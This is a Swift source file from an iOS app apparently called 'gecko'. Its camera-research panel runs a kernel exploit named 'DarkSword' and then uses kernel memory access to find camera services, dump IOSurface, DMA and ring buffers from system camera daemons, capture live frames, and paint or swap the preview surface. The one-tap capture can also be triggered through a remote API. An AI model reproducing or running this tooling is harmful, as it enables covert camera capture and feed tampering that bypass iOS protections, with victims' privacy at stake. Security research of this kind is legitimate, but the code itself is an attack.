//
//  CameraToolsView.swift
//  gecko
//
//  All camera-research tools (IOReg sweep, surface scans, frame dump,
//  paint demo) — extracted from ContentView.swift to cut its type-check
//  time. State and logic are self-contained.
//

import SwiftUI
import AVFoundation
import UIKit
import IOSurface

private var ioScanLogBuffer: [String] = []

// Userspace-observed plane offsets within the surface allocation:
// planeN_addr - IOSurfaceGetBaseAddress. The kernel +0x50 backing maps the
// same allocation, so backing+yoff is the plane-0 KVA — the kernel-side
// resolver pattern-verifies it before use.
// Sheet-visible + file logging for the plane-offset/VA capture path.
private func planeOffsetLog(_ s: String) {
    appendIoregDebugLine(s)
    ioScanLogBufferLock.lock()
    ioScanLogBuffer.append(s)
    ioScanLogBufferLock.unlock()
}

private func setKernelPlaneOffsets(pb: CVPixelBuffer) {
    // CVPixelBufferGetBaseAddressOfPlane returns NULL unless the buffer is
    // LOCKED (decodeUserspacePinned works precisely because it locks).
    CVPixelBufferLockBaseAddress(pb, .readOnly)
    defer { CVPixelBufferUnlockBaseAddress(pb, .readOnly) }
    guard let y = CVPixelBufferGetBaseAddressOfPlane(pb, 0),
          let uv = CVPixelBufferGetBaseAddressOfPlane(pb, 1) else {
        planeOffsetLog("plane addr: nil plane base even while locked")
        return
    }
    let ya = UInt(bitPattern: y), uva = UInt(bitPattern: uv)
    ioreg_set_preview_uva(UInt64(ya), UInt64(uva))
    planeOffsetLog(String(format: "plane addr: y=0x%llx uv=0x%llx uv-y=0x%llx",
                          UInt64(ya), UInt64(uva), uva > ya ? UInt64(uva - ya) : 0))

    // IOSurface diagnostics (plane-less base returns NULL for these
    // camera surfaces): compression/translation question only.
    guard let surf = CVPixelBufferGetIOSurface(pb)?.takeUnretainedValue() else {
        planeOffsetLog("plane addr: CVPixelBufferGetIOSurface nil")
        return
    }
    guard IOSurfaceLock(surf, .readOnly, nil) == 0 else {  // kIOReturnSuccess
        planeOffsetLog("plane addr: IOSurfaceLock failed")
        return
    }
    defer { IOSurfaceUnlock(surf, .readOnly, nil) }
    let sbase = IOSurfaceGetBaseAddress(surf)
    let sy = IOSurfaceGetBaseAddressOfPlane(surf, 0)
    let suv = IOSurfaceGetBaseAddressOfPlane(surf, 1)
    let s = UInt(bitPattern: sbase), sya = UInt(bitPattern: sy), suva = UInt(bitPattern: suv)
    planeOffsetLog(String(format:
        "plane addr: sbase=0x%llx surfY=0x%llx surfUV=0x%llx (surfY==y: %@)",
        UInt64(s), UInt64(sya), UInt64(suva), sya == ya ? "yes" : "no"))
    guard ya >= s, uva >= ya else { return }
    let yoff = UInt64(ya - s), uvoff = UInt64(uva - s)
    guard yoff < 64 * 1024 * 1024, uvoff < 64 * 1024 * 1024 else { return }
    ioreg_set_plane_offsets(yoff, uvoff)
    planeOffsetLog(String(format: "plane offsets: y=0x%llx uv=0x%llx", yoff, uvoff))
}
private let ioScanLogBufferLock = NSLock()

// Crash-proof debug log — file scope so C callbacks stay capture-free.
// After a crash: Files > On My iPhone > gecko > ioreg_debug.log
private func ioregDebugLogURL() -> URL {
    FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        .appendingPathComponent("ioreg_debug.log")
}

private func appendIoregDebugLine(_ line: String) {
    let url = ioregDebugLogURL()
    guard let data = (line + "\n").data(using: .utf8) else { return }
    if let h = try? FileHandle(forWritingTo: url) {
        h.seekToEndOfFile()
        h.write(data)
        try? h.close()
    } else {
        try? data.write(to: url)
    }
}

// R28 remote API: locked copy of the live one-tap transcript (partial while
// the run is in flight, full after completion; cleared at the next run).
func geckoIoScanLogSnapshot() -> [String] {
    ioScanLogBufferLock.lock()
    defer { ioScanLogBufferLock.unlock() }
    return ioScanLogBuffer
}

struct CameraToolsView: View {
    @State private var cameraScanActive = false
    @State private var cameraBgTaskID: UIBackgroundTaskIdentifier = .invalid
    @State private var showCameraPreview = false
    // Results live in the shared store and the sheet is hosted at
    // ContentView's root — see CameraResultsStore for why.
    // R28: @ObservedObject so oneTapRunning transitions (which can now be
    // driven remotely, not just by this view's buttons) re-render the UI.
    @ObservedObject private var results = CameraResultsStore.shared

    var body: some View {
        Group {
            Button {
                CameraToolsView.geckoOneTapFrameCapture()
            } label: {
                HStack {
                    Image(systemName: "camera.aperture")
                        .foregroundColor(.pink)
                    Text("Capture Frame — One Tap")
                    Spacer()
                    if results.oneTapRunning {
                        ProgressView()
                            .progressViewStyle(.circular)
                            .frame(width: 18, height: 18)
                    }
                }
            }
            .disabled(results.oneTapRunning)

            Button {
                runIORegCameraServices()
            } label: {
                HStack {
                    Image(systemName: "point.3.filled.connected.trianglepath.dotted")
                        .foregroundColor(.teal)
                    Text("Find Camera Services (IOReg)")
                    Spacer()
                    if results.oneTapRunning {
                        ProgressView()
                            .progressViewStyle(.circular)
                            .frame(width: 18, height: 18)
                    }
                }
            }
            .disabled(results.oneTapRunning)

            Button {
                runCaptureLiveFrame()
            } label: {
                HStack {
                    Image(systemName: "photo")
                        .foregroundColor(.cyan)
                    Text("Capture Live Frame (kernel)")
                    Spacer()
                    if results.oneTapRunning {
                        ProgressView()
                            .progressViewStyle(.circular)
                            .frame(width: 18, height: 18)
                    }
                }
            }
            .disabled(results.oneTapRunning)

            Button {
                runReferenceSurface()
            } label: {
                HStack {
                    Image(systemName: "cube.transparent")
                        .foregroundColor(.purple)
                    Text("Reference Surface")
                    Spacer()
                    if results.oneTapRunning {
                        ProgressView()
                            .progressViewStyle(.circular)
                            .frame(width: 18, height: 18)
                    }
                }
            }
            .disabled(results.oneTapRunning)

            Button {
                showCameraPreview.toggle()
            } label: {
                HStack {
                    Image(systemName: showCameraPreview ? "video.slash.fill" : "video.fill")
                        .foregroundColor(.green)
                    Text(showCameraPreview ? "Hide Camera" : "Show Front Camera")
                    Spacer()
                }
            }

            if showCameraPreview {
                FrontCameraPreview()
                    .frame(height: 300)
                    .clipShape(RoundedRectangle(cornerRadius: 12))
            }

            // Superseded tools (pre-chase resolver paths) — kept one tap
            // away, in their own section below the camera preview.
            Section("Legacy Tools") {
                Button {
                    runIOSurfaceScan()
                } label: {
                    HStack {
                        Image(systemName: "camera.viewfinder")
                            .foregroundColor(.orange)
                        Text("Scan Camera Surfaces")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    runDumpFrame()
                } label: {
                    HStack {
                        Image(systemName: "photo.on.rectangle.angled")
                            .foregroundColor(.blue)
                        Text("Dump Preview Frame")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    runDumpFullSurface()
                } label: {
                    HStack {
                        Image(systemName: "internaldrive")
                            .foregroundColor(.orange)
                        Text("Dump Full Surface (raw)")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    runDumpDMABuffer()
                } label: {
                    HStack {
                        Image(systemName: "memorychip")
                            .foregroundColor(.pink)
                        Text("Dump DMA Buffer (raw)")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    runScanRingBuffers()
                } label: {
                    HStack {
                        Image(systemName: "circle.grid.2x2")
                            .foregroundColor(.mint)
                        Text("Scan Ring Buffers")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    runPaintGreen()
                } label: {
                    HStack {
                        Image(systemName: "paintbrush.fill")
                            .foregroundColor(.green)
                        Text("Paint Preview Green")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    runSwapSurface()
                } label: {
                    HStack {
                        Image(systemName: "arrow.triangle.swap")
                            .foregroundColor(.red)
                        Text("Swap Surface (Red)")
                        Spacer()
                        if results.oneTapRunning {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning)

                Button {
                    if cameraScanActive {
                        stopCameraScan()
                    } else {
                        runCameraScan()
                    }
                } label: {
                    HStack {
                        Image(systemName: cameraScanActive ? "stop.circle.fill" : "camera.viewfinder")
                            .foregroundColor(cameraScanActive ? .red : .orange)
                        Text(cameraScanActive ? "Stop Camera Scan" : "Camera Surface Scan")
                        Spacer()
                        if cameraScanActive {
                            ProgressView()
                                .progressViewStyle(.circular)
                                .frame(width: 18, height: 18)
                        }
                    }
                }
                .disabled(results.oneTapRunning && !cameraScanActive)
            }
        }
    }

    // MARK: - IOSurface Scan

    private func runIOSurfaceScan() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        DispatchQueue.global(qos: .userInitiated).async {
            var logLines: [String] = []

            // Log callback — captures to a thread-safe global, read back after scan
            ioScanLogBuffer = []
            ioscan_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
            }

            // Try cameracaptured first (iOS 18+), fall back to mediaserverd
            let targets = ["cameracaptured", "mediaserverd"]
            var surfaces = [iosurface_info_t](repeating: iosurface_info_t(), count: 64)
            var totalFound = 0

            for target in targets {
                let count = ioscan_find_surfaces(
                    target,
                    &surfaces,
                    Int32(surfaces.count)
                )
                if count > 0 {
                    totalFound = Int(count)
                    logLines.append("Found \(count) surface(s) in \(target)")
                    break
                } else if count == 0 {
                    logLines.append("No surfaces in \(target)")
                } else {
                    logLines.append("\(target): process not found or scan failed")
                }
            }

            // Also do a port dump of cameracaptured/mediaserverd for diagnostic info
            var proc: UInt64 = 0
            var task: UInt64 = 0
            for target in targets {
                if ioscan_find_process(target, &proc, &task) == 0 {
                    logLines.append("Dumping ports for \(target)...")
                    ioscan_dump_ports(task, 500)
                    break
                }
            }

            // Collect log buffer
            ioScanLogBufferLock.lock()
            let buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()

            var parsed: [(index: UInt32, kobject: String, className: String, dims: String, format: String, backing: String)] = []
            for i in 0..<totalFound {
                let s = surfaces[i]
                let className = withUnsafePointer(to: s.class_name) { ptr in
                    ptr.withMemoryRebound(to: CChar.self, capacity: 64) { String(cString: $0) }
                }
                let dims = s.width > 0 ? "\(s.width)x\(s.height)" : ""
                let fmt: String
                if s.pixel_format != 0 {
                    let f = s.pixel_format
                    let c1 = Character(UnicodeScalar((f >> 24) & 0xFF)!)
                    let c2 = Character(UnicodeScalar((f >> 16) & 0xFF)!)
                    let c3 = Character(UnicodeScalar((f >> 8) & 0xFF)!)
                    let c4 = Character(UnicodeScalar(f & 0xFF)!)
                    fmt = "'\(c1)\(c2)\(c3)\(c4)' (0x\(String(f, radix: 16)))"
                } else { fmt = "" }
                let backing = s.backing_addr != 0 ? String(format: "0x%llx", s.backing_addr) : ""
                parsed.append((
                    index: s.port_index,
                    kobject: String(format: "0x%llx", s.kobject_addr),
                    className: className,
                    dims: dims,
                    format: fmt,
                    backing: backing
                ))
            }

            DispatchQueue.main.async {
                results.log = buffered + logLines
                results.surfaces = parsed
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    private func runReferenceSurface() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioscan_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
            }

            let result = ioscan_reference_surface()

            ioScanLogBufferLock.lock()
            let buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()

            var logLines = buffered
            if result > 0 {
                logLines.append("Reference surface found! Check dump above for kernel layout.")
            } else if result == 0 {
                logLines.append("Reference anchor established, 0 surfaces enumerated (distinct from failure — see codes above).")
            } else {
                logLines.append("Reference surface failed — branch code rc=\(result) (see M1 table in SESSION_HANDOFF).")
            }

            DispatchQueue.main.async {
                results.log = logLines
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    private func runSwapSurface() {
        results.oneTapRunning = true
        results.log = []

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioscan_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
            }

            ioscan_swap_surface()

            DispatchQueue.main.async {
                results.oneTapRunning = false
            }
        }
    }

    private func runCameraScan() {
        cameraScanActive = true
        results.log = ["Starting continuous camera scan..."]
        results.showResults = true

        cameraBgTaskID = UIApplication.shared.beginBackgroundTask {
            ioscan_camera_scan_stop()
        }

        let logTimer = Timer.scheduledTimer(withTimeInterval: 1.0, repeats: true) { _ in
            ioScanLogBufferLock.lock()
            let latest = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            if latest.count != results.log.count {
                results.log = latest
            }
        }

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioscan_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
            }

            let result = ioscan_camera_scan()

            ioScanLogBufferLock.lock()
            let buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()

            var logLines = buffered
            logLines.append("Camera scan stopped: \(result) candidate(s)")

            DispatchQueue.main.async {
                logTimer.invalidate()
                results.log = logLines
                cameraScanActive = false
                if cameraBgTaskID != .invalid {
                    UIApplication.shared.endBackgroundTask(cameraBgTaskID)
                    cameraBgTaskID = .invalid
                }
            }
        }
    }

    private func stopCameraScan() {
        ioscan_camera_scan_stop()
    }

    // MARK: - Dump Preview Frame (read-only pixel proof)

    private func runDumpFrame() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []
        results.dumpImage = nil
        results.dumpImage2 = nil
        results.dumpImage3 = nil

        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            // Frame-triggered dump: wait for a NEW frame to land, then
            // read the surface immediately — it must hold the just-
            // delivered frame if the delivery path uses this backing.
            let startFrames = CameraSessionHolder.shared.framesDelivered
            var waited = 0.0
            while CameraSessionHolder.shared.framesDelivered <= startFrames && waited < 4.0 {
                Thread.sleep(forTimeInterval: 0.05)
                waited += 0.05
            }
            let snap = CameraSessionHolder.shared.frameCounter.pinnedFrameSnapshot()
            let psid = snap.sid
            ioreg_set_preview_sid(psid)
            // Pin the exact buffer whose id we just took, for the WHOLE
            // dump: the hash-table walk takes ~1-2s and new frames keep
            // arriving; without a pin, the ring recycles this surface out
            // of the kernel hash table mid-walk ("sid NOT in hash table").
            let pin = snap.pin

            // Userspace decode FIRST (zero kernel ops): gives the pattern the
            // C resolver needs to defeat the ring's surface-id recycling.
            var userPrefix: Data? = nil
            var resultImage3: UIImage? = nil
            var userLog: String? = nil
            if let pb = pin {
                let (imgU, logU, prefixU) = decodeUserspacePinned(pb: pb)
                userLog = logU
                resultImage3 = imgU
                userPrefix = prefixU
                if let prefixU {
                    prefixU.withUnsafeBytes { rb in
                        ioreg_set_verify_pattern(
                            rb.baseAddress?.assumingMemoryBound(to: UInt8.self), rb.count)
                    }
                }
                setKernelPlaneOffsets(pb: pb)
            }

            let binURL = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
                .appendingPathComponent("preview_frame.bin")
            var geomBuf = [CChar](repeating: 0, count: 64)
            let rc = withExtendedLifetime(pin) {
                binURL.path.withCString { path in
                    geomBuf.withUnsafeMutableBufferPointer { gptr in
                        ioreg_dump_preview_frame(path, gptr.baseAddress, gptr.count)
                    }
                }
            }

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            if let userLog { buffered.append(userLog) }

            var resultImage: UIImage? = nil
            var resultImage2: UIImage? = nil
            if rc == 0, let data = try? Data(contentsOf: binURL) {
                let geom = String(cString: geomBuf)
                buffered.append("geometry: \(geom)")
                resultImage = decodeFrame(data: data, geom: geom)
                resultImage2 = decode12BitLuma(data: data, geom: geom)
                buffered.append(frameRowStats(data: data, geom: geom))
                buffered.append(resultImage != nil || resultImage2 != nil
                    ? "decoded OK — images below (Share to save)"
                    : "decode failed — raw .bin kept at Documents/preview_frame.bin")
            } else {
                buffered.append("dump failed — see log above.")
            }

            // Reconcile: does the kernel dump START with the same pixels the
            // userspace plane-0 starts with? (Sanity check on the resolver.)
            if let data = try? Data(contentsOf: binURL), let prefix = userPrefix {
                let n = min(16, prefix.count, data.count)
                if n > 0 && data.prefix(n) == prefix.prefix(n) {
                    buffered.append("reconcile: backing+0 == userspace plane-0 (addresses match)")
                } else if let hit = data.range(of: prefix.prefix(16)) {
                    buffered.append(String(format:
                        "reconcile: userspace plane-0 starts at backing+0x%zx — dump offset was WRONG",
                        hit.lowerBound))
                } else {
                    buffered.append("reconcile: userspace pattern NOT FOUND in dump region — wrong surface/backing")
                }
            }

            DispatchQueue.main.async {
                results.dumpImage = resultImage
                results.dumpImage2 = resultImage2
                results.dumpImage3 = resultImage3
                results.log = buffered
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    // MARK: - Dump Full Surface (raw, for offline dissection)

    private func runDumpFullSurface() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        // Ensure a live stream + a captured preview sid.
        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            var waited = 0.0
            while CameraSessionHolder.shared.framesDelivered == 0 && waited < 3.0 {
                Thread.sleep(forTimeInterval: 0.1)
                waited += 0.1
            }
            // Pin for the whole dump: ~37k reads take ~30s, the ring must
            // not recycle this surface mid-read. Id-only resolution is fine
            // here — offline analysis locates the planes by content.
            let snap = CameraSessionHolder.shared.frameCounter.pinnedFrameSnapshot()
            ioreg_set_preview_sid(snap.sid)
            let pin = snap.pin

            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            let backURL = docs.appendingPathComponent("surface_full.bin")
            let objURL = docs.appendingPathComponent("surface_obj.bin")
            let rc = withExtendedLifetime(pin) {
                backURL.path.withCString { bp in
                    objURL.path.withCString { op in
                        ioreg_dump_full_surface(bp, op)
                    }
                }
            }

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            buffered.append(rc == 0
                ? "Full surface dumped — share surface_full.bin + surface_obj.bin below."
                : "Full dump truncated/failed — share whatever was written plus this log.")

            DispatchQueue.main.async {
                results.fullDumpURLs = [backURL, objURL]
                results.log = buffered
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    // MARK: - Dump DMA Buffer (raw, the actual pixel data)

    private func runDumpDMABuffer() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            var waited = 0.0
            while CameraSessionHolder.shared.framesDelivered == 0 && waited < 3.0 {
                Thread.sleep(forTimeInterval: 0.1)
                waited += 0.1
            }
            // Pin for the read — the DMA buffer is discovered from the
            // pinned surface's kernel object (obj+0x30 IOMemoryDescriptor
            // -> +0x60 IORange array of {phys,len} segments).
            let snap = CameraSessionHolder.shared.frameCounter.pinnedFrameSnapshot()
            ioreg_set_preview_sid(snap.sid)
            let pin = snap.pin

            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            let dmaURL = docs.appendingPathComponent("surface_dma.bin")
            let rc = withExtendedLifetime(pin) {
                dmaURL.path.withCString { dp in
                    ioreg_dump_dma_buffer(dp)
                }
            }

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            buffered.append(rc == 0
                ? "DMA buffer dumped — share surface_dma.bin below."
                : "DMA dump truncated/failed — share whatever was written plus this log.")

            DispatchQueue.main.async {
                results.fullDumpURLs = [dmaURL]
                results.log = buffered
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    // MARK: - Scan Ring Buffers (ISP's real 12-bit frame buffers)

    private func runScanRingBuffers() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            let dmaURL = docs.appendingPathComponent("surface_dma.bin")
            let rc = dmaURL.path.withCString { dp in
                ioreg_scan_ring_buffers(dp)
            }

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            buffered.append(rc == 0
                ? "Ring buffer dumped — share surface_dma.bin below."
                : "Ring scan failed/none — see log (run Reference Surface first if needed).")

            DispatchQueue.main.async {
                results.fullDumpURLs = [dmaURL]
                results.log = buffered
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    // MARK: - Capture Frame — One Tap (exploit → ring → image)
    //
    // The full chain in a single tap: DarkSword up (if it isn't already),
    // preview session live, Reference Surface anchor, IOReg sweep for the
    // AppleH13CamIn service, then camring's registry walk (7.0 model:
    // service+0x1db0 = wrapper*[surfaceId]) reads one frame out of the
    // live DMA ring and the RAW12 luma decode renders it in-app. The bin
    // and a decoded PNG both land in Documents for sharing.

    // R28: static + store-held state so the remote API can run the exact
    // same code path as the button (no view instance required — this view
    // lives behind a lazy NavigationLink).
    static func geckoOneTapFrameCapture() {
        let results = CameraResultsStore.shared
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []
        results.dumpImage2 = nil

        func logLine(_ s: String) {
            ioScanLogBufferLock.lock()
            ioScanLogBuffer.append(s)
            ioScanLogBufferLock.unlock()
            appendIoregDebugLine(s)
        }

        func afterPrimitive() {
            DispatchQueue.global(qos: .userInitiated).async {
                ioScanLogBuffer = []
                ioreg_set_log_callback { msg in
                    guard let msg = msg else { return }
                    let line = String(cString: msg)
                    ioScanLogBufferLock.lock()
                    ioScanLogBuffer.append(line)
                    ioScanLogBufferLock.unlock()
                    appendIoregDebugLine(line)
                }

                // Camera must be streaming: the ring only holds live
                // wrappers while the ISP is writing frames.
                CameraSessionHolder.shared.start()
                var waited = 0.0
                while CameraSessionHolder.shared.framesDelivered < 10 && waited < 8.0 {
                    Thread.sleep(forTimeInterval: 0.1)
                    waited += 0.1
                }
                let frames = CameraSessionHolder.shared.framesDelivered
                logLine(frames >= 10
                        ? "capture session RUNNING (\(frames) frames, warm) — ring is live"
                        : frames > 0
                        ? "!! camera BARELY streaming (\(frames) frames after 8s) — proceeding on a cold pipeline"
                        : "!! no frames after 8s — camera held elsewhere?")

                // Reference Surface anchor (light, prerequisite for the sweep).
                // M1: ioscan's own diagnostics MUST reach this transcript —
                // previously they went nowhere in the one-tap flow, so rc=-1
                // carried no branch information.
                ioscan_set_log_callback { msg in
                    guard let msg = msg else { return }
                    // slog already prefixes "(ioscan) " — do not double it
                    logLine(String(cString: msg))
                }
                // R6: utils diagnostics (proclist traversal) reach this transcript too
                utils_set_log_callback { msg in
                    guard let msg = msg else { return }
                    logLine(String(cString: msg))
                }
                let refrc = ioscan_reference_surface()
                let refBranch = [
                    -1: "exploit not ready", -2: "IOSurface framework load",
                    -3: "IOSurfaceCreate symbol", -4: "surface create",
                    -5: "proc not found", -6: "IPC table resolve",
                    -7: "reference not found in port walk"
                ][Int(refrc)] ?? (refrc == 0 ? "anchor established, 0 surfaces enumerated"
                                             : refrc > 0 ? "found \(refrc) surfaces" : "unknown")
                logLine("reference surface: rc=\(refrc) (\(refBranch))")
                if refrc < 0 {
                    logLine("!! reference FAILED: reference-dependent phases (surface tagging, pinning, surface-graph probe) unavailable; independent phases (diag-port, plane walk) continue")
                }
                logLine(String(format: "ops(best-effort): after-reference total=%llu", ds_get_op_count()))

                // Sweep for the CamIn service. The preview sid pin keeps
                // the resolution on the right surface generation.
                let snap = CameraSessionHolder.shared.frameCounter.pinnedFrameSnapshot()
                ioreg_set_preview_sid(snap.sid)
                let previewPin = snap.pin
                // AUTO-ANCHOR ONLY — unless the remote API forced one
                // (R32 /settings/anchor): g_forced_anchor==0 means auto mode
                // is already the default, so the old hard reset here only
                // served to clobber a remotely-forced anchor.
                ioreg_set_target_metaclass(0xfffffff00a743288)   // AppleH13CamIn metaclass global — THIS device: iPhone14,7 / 18.7 22H20
                                                    // (kc+0x373f288, IPSW-verified; the old 22G100/iPhone13 constant panicked this kernel)
                let nodeCallback: ioreg_node_callback_t = { _ in true }
                let _ = withExtendedLifetime(previewPin) {
                    ioreg_find_camera_services(nodeCallback)
                }
                logLine(String(format: "ops(best-effort): after-sweep total=%llu", ds_get_op_count()))
                let camin = ioreg_get_camin_service()
                if camin == 0 {
                    logLine("!! AppleH13CamIn service not found by the sweep — cannot walk the registry")
                    DispatchQueue.main.async {
                        ioScanLogBufferLock.lock()
                        let buffered = ioScanLogBuffer
                        ioScanLogBufferLock.unlock()
                        results.log = buffered
                        results.oneTapRunning = false
                        results.oneTapRuns += 1
                        results.showResults = true
                        // R30: nuke-style primitive teardown after every camera-suite run
                        GeckoManager.shared.teardownAppAction { tok, terr in
                            globallogger.log("[camera] primitive teardown: \(tok ? "PASS" : "FAIL — \(terr ?? "unknown")")")
                        }
                    }
                    return
                }
                logLine(String(format: "AppleH13CamIn service: 0x%llx", camin))

                // Registry walk + frame read + decode + save.
                let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
                let binURL = docs.appendingPathComponent("live_frame.bin")
                var geom = [CChar](repeating: 0, count: 160)
                let rc = binURL.path.withCString { p in
                    camring_capture_frame(camin, p, &geom, 160)
                }
                let geomStr = String(cString: geom)
                if let report = String(validatingUTF8: camring_last_report()) {
                    for line in report.split(separator: "\n") { logLine("camring: \(line)") }
                }

                logLine(String(format: "ops(best-effort): after-camring total=%llu", ds_get_op_count()))
                var urls: [URL] = [binURL]
                var decodedImage: UIImage? = nil
                if rc == 0, let data = try? Data(contentsOf: binURL) {
                    logLine("geom: \(geomStr)")
                    if let img = decode12BitLuma(data: data, geom: geomStr) {
                        decodedImage = img
                        if let png = img.pngData() {
                            let pngURL = docs.appendingPathComponent("live_frame.png")
                            try? png.write(to: pngURL)
                            urls.append(pngURL)
                            logLine("decoded RAW12 luma \(Int(img.size.width))x\(Int(img.size.height)) — saved live_frame.png")
                        }
                    } else {
                        logLine("!! RAW12 luma decode failed for geom '\(geomStr)'")
                    }
                } else if rc == 1 {
                    // M1r3: the specific verdict (no_heuristic_match vs
                    // no_sane_candidate vs …) is in the camring report lines
                    // above — no summary overclaim here.
                    logLine("No capture — see camring verdict in the report lines above")
                } else {
                    logLine("Capture failed — see camring lines above")
                }

                DispatchQueue.main.async {
                    ioScanLogBufferLock.lock()
                    var buffered = ioScanLogBuffer
                    ioScanLogBufferLock.unlock()
                    buffered.append(String(cString: camring_last_report()).isEmpty
                        ? "" : "report: \(String(cString: camring_last_report()))")
                    results.log = buffered.filter { !$0.isEmpty }
                    results.fullDumpURLs = urls
                    results.dumpImage2 = decodedImage
                    results.oneTapRunning = false
                    results.oneTapRuns += 1
                    results.showResults = true
                    // R30: nuke-style primitive teardown after every camera-suite run
                    GeckoManager.shared.teardownAppAction { tok, terr in
                        globallogger.log("[camera] primitive teardown: \(tok ? "PASS" : "FAIL — \(terr ?? "unknown")")")
                    }
                }
            }
        }

        // Exploit first, if the primitive isn't already up this boot.
        if GeckoManager.shared.dsready {
            logLine("primitive already up (kernel_base \(String(format: "0x%llx", GeckoManager.shared.kernbase)))")
            afterPrimitive()
        } else {
            logLine("running DarkSword exploit…")
            GeckoManager.shared.run { success in
                if success {
                    afterPrimitive()
                } else {
                    logLine("!! exploit failed — no primitive, no capture")
                    DispatchQueue.main.async {
                        ioScanLogBufferLock.lock()
                        let buffered = ioScanLogBuffer
                        ioScanLogBufferLock.unlock()
                        results.log = buffered
                        results.oneTapRunning = false
                        results.oneTapRuns += 1
                        results.showResults = true
                        // R30: nuke-style primitive teardown after every camera-suite run
                        GeckoManager.shared.teardownAppAction { tok, terr in
                            globallogger.log("[camera] primitive teardown: \(tok ? "PASS" : "FAIL — \(terr ?? "unknown")")")
                        }
                    }
                }
            }
        }
    }

